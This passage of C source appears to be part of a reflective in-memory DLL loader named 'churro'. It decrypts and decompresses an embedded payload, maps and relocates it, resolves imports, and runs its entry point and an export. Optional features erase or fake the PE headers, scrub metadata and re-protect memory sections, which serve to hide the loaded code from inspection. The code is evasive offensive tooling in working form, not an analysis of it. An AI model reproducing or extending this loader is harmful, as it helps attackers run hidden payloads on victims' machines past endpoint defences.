  if (!(config.flags & 64) || !context.active) return BAD_CONFIG;
  if (!section_enter(&context.a, 3)) return PROTECTION;
  if (!section_protect(&context.a, 0, 0, PAGE_EXECUTE_READWRITE)) return PROTECTION;
  u32 status = OK;
  if (context.native_module) {
    if (!(config.flags & 256) && context.a.unload(context.native_module) < 0) status = IMPORTS;
  } else {
    if (!tls_callbacks(context.image, &context.p, 3)) status = TLS;
    if (context.p.entry && !((dllmain_fn)(context.image + context.p.entry))(context.image, 3, 0)) status = DLL_INIT;
    if (context.function_table && !context.a.delete_table(context.function_table)) status = UNWIND;
    while (context.count) context.a.unload(context.modules[--context.count]);
    if (!(config.flags & 256) && context.a.unmap_view((void *)(uptr)-1, context.image) < 0) status = PROTECTION;
  }
  if (context.loader_table && !context.a.delete_table(context.loader_table)) status = UNWIND;
  struct api a = context.a;
  void **modules = context.modules;
  u8 *section_headers = context.section_headers;
  u32 section_count = context.p.section_count;
  int writable = section_protect(&a, 0, 0, PAGE_EXECUTE_READWRITE);
  memset(&context, 0, sizeof(context));
  if (modules) { memset(modules, 0, MAX_MODULES * sizeof(void *)); a.free(modules, 0, MEM_RELEASE); }
  if (section_headers) { memset(section_headers, 0, section_count * 40); a.free(section_headers, 0, MEM_RELEASE); }
  if (!writable) {
    section_protect(&a, 0, 0, PAGE_EXECUTE_READ);
    return PROTECTION;
  }
  if (!section_leave(&a, 3) && !status) status = PROTECTION;
  if (!section_protect(&a, 0, 0, PAGE_EXECUTE_READ) && !status) status = PROTECTION;
  return status;
}

START_ATTRIBUTES
u32 ENTRY_ABI churro_start(void) {
  if (config.magic[0] != 'C' || config.magic[1] != 'H' || config.magic[2] != 'U' ||
      config.magic[3] != 'R' || config.magic[4] != 'R' || config.magic[5] != 'O' ||
      config.magic[6] != '0' || config.magic[7] != '1' || config.version != 2 ||
      config.flags > 1023 || !config.packed_len || !config.raw_len ||
      config.packed_len > MAX_IMAGE || config.raw_len > MAX_IMAGE ||
      (!(config.flags & 1) && config.packed_len != config.raw_len) ||
      config.decode_len < 480 || config.decode_len > MAX_IMAGE ||
      (!(config.flags & 64) && config.reserved) || ((config.flags & 64) && !config.reserved) ||
      ((config.flags & 8) && (config.flags & 16)) ||
      ((config.flags & 256) && !(config.flags & 64)) ||
      ((config.flags & 24) && !config.path[0])) return BAD_CONFIG;

  struct api a;
  struct pe p;
  memset(&a, 0, sizeof(a));
  memset(&p, 0, sizeof(p));
  const u8 *raw = churro_payload;
  u8 *unpacked = 0, *image = 0, *decoy_headers = 0, *section_headers = 0;
  void **modules = 0;
  void *function_table = 0, *loader_table = 0, *section = 0, *native_module = 0;
  u32 count = 0, status = OK, raw_len = config.raw_len;

  /* HASH is needed to discover the protection APIs themselves. The initial
   * mapping must therefore be writable when its group is encrypted. */
  if (!section_enter(&a, 0)) { status = PROTECTION; goto done; }
  if (!bootstrap(&a)) { status = BOOTSTRAP; goto done; }
  if (!section_leave(&a, 0)) { status = PROTECTION; goto done; }
#if IS_64
  {
    u8 *pdata_start, *pdata_end;
    SECTION_ADDRESS(pdata_start, churro_pdata_start);
    SECTION_ADDRESS(pdata_end, churro_pdata_end);
    size_t bytes = (size_t)(pdata_end - pdata_start);
#if defined(__aarch64__)
    const u32 record_size = 8;
#else
    const u32 record_size = 12;
#endif
    if (bytes && (bytes % record_size || !a.add_table(pdata_start, (u32)(bytes / record_size), (u64)(uptr)churro_start))) {
      status = UNWIND; goto done;
    }
    if (bytes) loader_table = pdata_start;
  }
#endif

  if (config.flags & 2) {
    if (!section_enter(&a, 1)) { status = PROTECTION; goto done; }
    u32 old;
    if (!a.protect((void *)raw, config.packed_len, PAGE_READWRITE, &old)) { status = PROTECTION; goto done; }
    payload_crypt(config.key, config.counter, (u8 *)raw, config.packed_len);
    if (!section_leave(&a, 1)) { status = PROTECTION; goto done; }
  }

  /* All profiles finish bootstrap with a read-only payload and an RX loader.
   * Randomized output also protects its native decoder prefix. Section gates
   * temporarily restore RWX across the loader so resident state stays writable. */
  {
    u32 old;
    u8 *loader = (u8 *)churro_start;
    size_t loader_len = (size_t)config.decode_len;
    if (config.flags & 2) { loader -= DECODER_SIZE; loader_len += DECODER_SIZE; }
    if (!a.protect((void *)raw, config.packed_len, PAGE_READONLY, &old) ||
        !a.protect(loader, loader_len, PAGE_EXECUTE_READ, &old) ||
        !a.flush((void *)(uptr)-1, loader, loader_len)) {
      status = PROTECTION; goto done;
    }
  }

  if (config.flags & 1) {
    unpacked = a.alloc(0, raw_len, MEM_COMMIT_RESERVE, PAGE_READWRITE);
    if (!unpacked) { status = ALLOCATION; goto done; }
    if (!section_enter(&a, 2)) { status = PROTECTION; goto done; }
    int depacked = depack_ap32(raw, config.packed_len, unpacked, raw_len);
    if (!section_leave(&a, 2) && depacked) { status = PROTECTION; goto done; }
    if (!depacked) { status = COMPRESSION; goto done; }
    raw = unpacked;
  }

  if (!section_enter(&a, 3)) { status = PROTECTION; goto done; }
  if (!parse_pe(raw, raw_len, &p)) { status = BAD_PE; goto done; }
  if (!config.export_rva || !executable(&p, config.export_rva) ||
      (p.entry && !executable(&p, p.entry))) { status = EXPORT; goto done; }
  if (config.flags & 64) {
    section_headers = a.alloc(0, p.section_count * 40, MEM_COMMIT_RESERVE, PAGE_READWRITE);
    if (!section_headers) { status = ALLOCATION; goto done; }
    memcpy(section_headers, p.sections, p.section_count * 40);
    p.sections = section_headers;
  }
  if (config.flags & 16) {
    u32 path_len;
    if (!string_len(config.path, sizeof(config.path), 0, sizeof(config.path), &path_len)) { status = BAD_CONFIG; goto done; }
    native_module = load_module(&a, config.path, path_len);
    if (!native_module) { status = IMPORTS; goto done; }
    if (config.flags & 128 && (status = scrub_metadata(&a, native_module, &p, 1))) goto done;
    if (config.flags & 4) {
      if (protect_view(&a, native_module, p.headers, PAGE_READWRITE) < 0) { status = PROTECTION; goto done; }
      memset(native_module, 0, p.headers);
      if (protect_view(&a, native_module, p.headers, PAGE_READONLY) < 0) { status = PROTECTION; goto done; }
    }
    if (unpacked) { memset(unpacked, 0, raw_len); a.free(unpacked, 0, MEM_RELEASE); unpacked = 0; }
    if (config.flags & 64) {
      if (!section_protect(&a, 0, 0, PAGE_EXECUTE_READWRITE)) { status = PROTECTION; goto done; }
      context.a = a; context.p = p; context.native_module = native_module;
      context.p.data_dirs = context.p.directory_storage;
      context.loader_table = loader_table; context.section_headers = section_headers; context.active = 1;
      if (!section_protect(&a, 0, 0, PAGE_EXECUTE_READ)) { status = PROTECTION; goto done; }
    }
    if (!section_leave(&a, 3)) { status = PROTECTION; goto done; }
    ((export_fn)(native_module + config.export_rva))();
    goto done;
  }
  if (!section_image(&a, &p, &section, &image, &decoy_headers)) { status = ALLOCATION; goto done; }
  modules = a.alloc(0, MAX_MODULES * sizeof(void *), MEM_COMMIT_RESERVE, PAGE_READWRITE);
  if (!image || !modules) { status = ALLOCATION; goto done; }
  memcpy(image, raw, p.headers);
  for (u32 i = 0; i < p.section_count; ++i) {
    const u8 *s = p.sections + i * 40;
    u32 size = read32(s + 16);
    if (size) memcpy(image + read32(s + 12), raw + read32(s + 20), size);
  }
  if (!relocate(image, &p)) { status = RELOCATION; goto done; }
  if (!imports(&a, image, &p, modules, &count, 0) || !imports(&a, image, &p, modules, &count, 1)) {
    status = IMPORTS; goto done;
  }
  if (config.flags & 128 && (status = scrub_metadata(&a, image, &p, 0))) goto done;
  a.close(section); section = 0;
  if (config.flags & 4) {
    if (config.flags & 8) memcpy(image, decoy_headers, p.headers);
    else memset(image, 0, p.headers);
  }
  status = protect_image(&a, image, &p);
  if (status) goto done;
#if IS_64
  {
    u32 rva = read32(p.data_dirs + 3 * 8), length = read32(p.data_dirs + 3 * 8 + 4);
#if defined(__aarch64__)
    const u32 record_size = 8;
#else
    const u32 record_size = 12;
#endif
    if (rva) {
      if (length % record_size || !a.add_table(image + rva, length / record_size, (u64)(uptr)image)) {
        status = UNWIND; goto done;
      }
      function_table = image + rva;
    }
  }
#endif
  if (!tls_callbacks(image, &p, 1)) { status = TLS; goto done; }
  if (p.entry && !((dllmain_fn)(image + p.entry))(image, 1, 0)) { status = DLL_INIT; goto done; }
  if (modules && !(config.flags & 64)) {
    memset(modules, 0, MAX_MODULES * sizeof(void *));
    a.free(modules, 0, MEM_RELEASE); modules = 0;
  }
  if (unpacked) {
    memset(unpacked, 0, raw_len);
    a.free(unpacked, 0, MEM_RELEASE); unpacked = 0;
  }
  if (decoy_headers) { memset(decoy_headers, 0, p.headers); a.free(decoy_headers, 0, MEM_RELEASE); decoy_headers = 0; }
  if (config.flags & 64) {
    if (!section_protect(&a, 0, 0, PAGE_EXECUTE_READWRITE)) { status = PROTECTION; goto done; }
    context.a = a; context.p = p; context.image = image; context.modules = modules;
    context.p.data_dirs = context.p.directory_storage;
    context.function_table = function_table; context.loader_table = loader_table; context.count = count;
    context.section_headers = section_headers; context.active = 1;
    if (!section_protect(&a, 0, 0, PAGE_EXECUTE_READ)) { status = PROTECTION; goto done; }
  }
  if (!section_leave(&a, 3)) { status = PROTECTION; goto done; }
  ((export_fn)(image + config.export_rva))();
  /* Successful DLLs, dependencies and unwind registration stay resident:
   * Go/Rust runtimes can retain threads and callbacks after this return. */
done:
  if (!sections_reset(&a) && !status) status = PROTECTION;
  if (!(config.flags & 64) && loader_table) {
    if (!a.delete_table(loader_table) && !status) status = UNWIND;
    loader_table = 0;
  }
  if (status) {
    if (function_table) a.delete_table(function_table);
    if (loader_table) a.delete_table(loader_table);
    while (count) a.unload(modules[--count]);
    if (native_module) a.unload(native_module);
    if (image) a.unmap_view((void *)(uptr)-1, image);
    section_protect(&a, 0, 0, PAGE_EXECUTE_READWRITE);
    context.active = 0;
  }
  if (section) a.close(section);
  if (section_headers && !context.active) { memset(section_headers, 0, p.section_count * 40); a.free(section_headers, 0, MEM_RELEASE); }
  if (decoy_headers) { memset(decoy_headers, 0, p.headers); a.free(decoy_headers, 0, MEM_RELEASE); }
  if (modules && !context.active) { memset(modules, 0, MAX_MODULES * sizeof(void *)); a.free(modules, 0, MEM_RELEASE); }
  if (unpacked) { memset(unpacked, 0, raw_len); a.free(unpacked, 0, MEM_RELEASE); }
  if (a.kernel_ref) a.unload(a.kernel_ref);
  return status;
}
